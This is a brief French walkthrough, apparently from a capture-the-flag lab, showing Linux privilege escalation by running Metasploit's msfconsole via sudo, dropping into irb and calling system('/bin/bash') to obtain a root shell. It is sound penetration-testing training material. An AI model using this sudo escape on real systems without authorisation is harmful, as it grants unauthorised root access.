---
icon: terminal
---

# Sudo (Metasploit) - Élévation de privilèges Linux

On vérifie les permissions `sudo` :

```bash
sudo -l
```

<figure><img src="../../.gitbook/assets/{03C8AACD-67A2-4F59-8D25-34A880EE9ED6}.png" alt=""><figcaption></figcaption></figure>

On découvre que nous pouvons exécuter `Metasploit` en tant que `root` :

```bash
sudo /opt/metasploit-framework-6.0.9/msfconsole
```

<figure><img src="../../.gitbook/assets/{3FC227BC-F9F4-45A6-A979-913A8C6AB152}.png" alt=""><figcaption></figcaption></figure>

Dans `msfconsole`, nous ouvrons une shell Ruby interactive :

```ruby
irb
```

Puis nous exécutons un shell Bash :

```ruby
system("/bin/bash")
```

Nous sommes maintenant `root` et pouvons lire le flag `root.txt` ! 🎉

<figure><img src="../../.gitbook/assets/image (2907).png" alt=""><figcaption></figcaption></figure>
